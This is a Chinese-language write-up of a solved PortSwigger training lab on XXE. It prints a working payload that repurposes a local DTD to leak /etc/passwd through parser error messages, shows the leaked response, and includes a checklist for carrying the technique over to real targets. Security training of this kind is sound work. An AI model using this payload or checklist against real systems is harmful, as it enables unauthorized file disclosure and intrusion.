# XXE-01：复用本地 DTD 触发报错回显（EXPERT，Solved）

| 项 | 内容 |
|---|---|
| 靶场 | PortSwigger · Exploiting XXE to retrieve data by repurposing a local DTD |
| 实例 | `0a4d00950479f6f780f530df0002009b.web-security-academy.net` |
| 目标 | 让报错信息里带出 `/etc/passwd` |
| 结果 | **Solved**（一次 POST 命中） |
| 手法 | 引用 `/usr/share/yelp/dtd/docbookx.dtd`，重定义 `ISOamso` 实体造异常 |

## 一、Payload

```
POST /product/stock
Content-Type: application/xml
```

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE message [
<!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd">
<!ENTITY % ISOamso '
<!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
<!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///nonexistent/&#x25;file;&#x27;>">
&#x25;eval;
&#x25;error;
'>
%local_dtd;
]>
<stockCheck><productId>1</productId><storeId>1</storeId></stockCheck>
```

## 二、响应

```
400
"XML parser exited with error: java.io.FileNotFoundException: /nonexistent/root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
...
peter:x:12001:12001::/home/peter:/bin/bash
carlos:x:12002:12002::/home/carlos:/bin/bash
academy:x:10000:10000::/academy:/bin/bash
```

后端是 Java，异常信息把「打不开的路径」原样吐了出来，而路径里拼的正是 `/etc/passwd` 的内容。

## 三、为什么这样能读文件

| 步骤 | 作用 |
|---|---|
| `%local_dtd;` 引入系统自带的 `docbookx.dtd` | 这个 DTD 是**本地可信文件**，解析器允许加载；绕开了「禁止外部 DTD」的限制 |
| 重定义 `%ISOamso;` | 同名参数实体会覆盖 DTD 里的定义，等于把我们的代码塞进可信 DTD 的执行流 |
| `%file;` | 实体内容 = `file:///etc/passwd` 的文件内容 |
| `%eval;` 生成 `%error;` | 把一个实体声明**当作字符串**拼出来：`<!ENTITY % error SYSTEM 'file:///nonexistent/%file;'>` |
| `%error;` 被引用 | 解析器去加载 `/nonexistent/<passwd 内容>` → 文件不存在 → 抛异常，异常消息里带上整段路径 |

关键点：**不需要回显、不需要出网**。数据被塞进「必定失败」的 SYSTEM 标识符，靠异常消息带出来。

## 四、证据

| 编号 | 内容 | 获取方式 |
|---|---|---|
| E1 | 正常 XML 可解析 | `POST /product/stock` 良性 body → 200 |
| E2 | 报错带出 passwd | 同一接口 + DTD payload → 400，body 含 `root:x:0:0:` 等完整行 |
| E3 | 判分 | 首页 `is-solved` / `Congratulations`（`runs/_data/m14_home.html`） |

## 五、可迁移到真实目标

```
① 先确认 XML 可控 + 解析器报错回显（把 productId 改成非法值看报错格式）
② 找本地 DTD（不同发行版/中间件各有一套）：
   /usr/share/yelp/dtd/docbookx.dtd              → ISOamso
   /usr/share/xml/fontconfig/fonts.dtd
   /usr/share/alsa/alsa.conf.d/*.conf
   /etc/…、中间件自带 jar 内的 .dtd
③ 有没有可用的实体名，用「重定义后是否报错」来爆破：
   <!ENTITY % 名字 '...'>  %local_dtd;
④ 数据外带三种：报错回显（本例）、OOB（DNS/HTTP）、盲注式逐字符
⑤ 参数实体被禁用时，退回 XInclude / 外部 DTD 托管 / SOAP 等其它入口
```

## 六、教训

1. **「不显示解析结果」不等于安全**。把文件内容拼进一个注定失败的 SYSTEM 路径，异常消息就是回显通道。
2. **本地 DTD 是最稳的跳板**：不用自己托管 DTD、不受出网限制，还能绕过「外部 DTD 禁止」的策略（很多解析器只放行本地已知 DTD）。
3. **实体名要按系统猜**：`ISOamso` 是 Yelp DTD 里的，换个镜像可能就得换 `fonts.dtd` 的实体；先枚举文件是否存在（报错差异），再枚举实体名。
4. **后端语言从报错里读**：这里是 `java.io.FileNotFoundException`，说明是 Java 解析器 —— 决定了它对参数实体、外部 DTD 的默认行为。
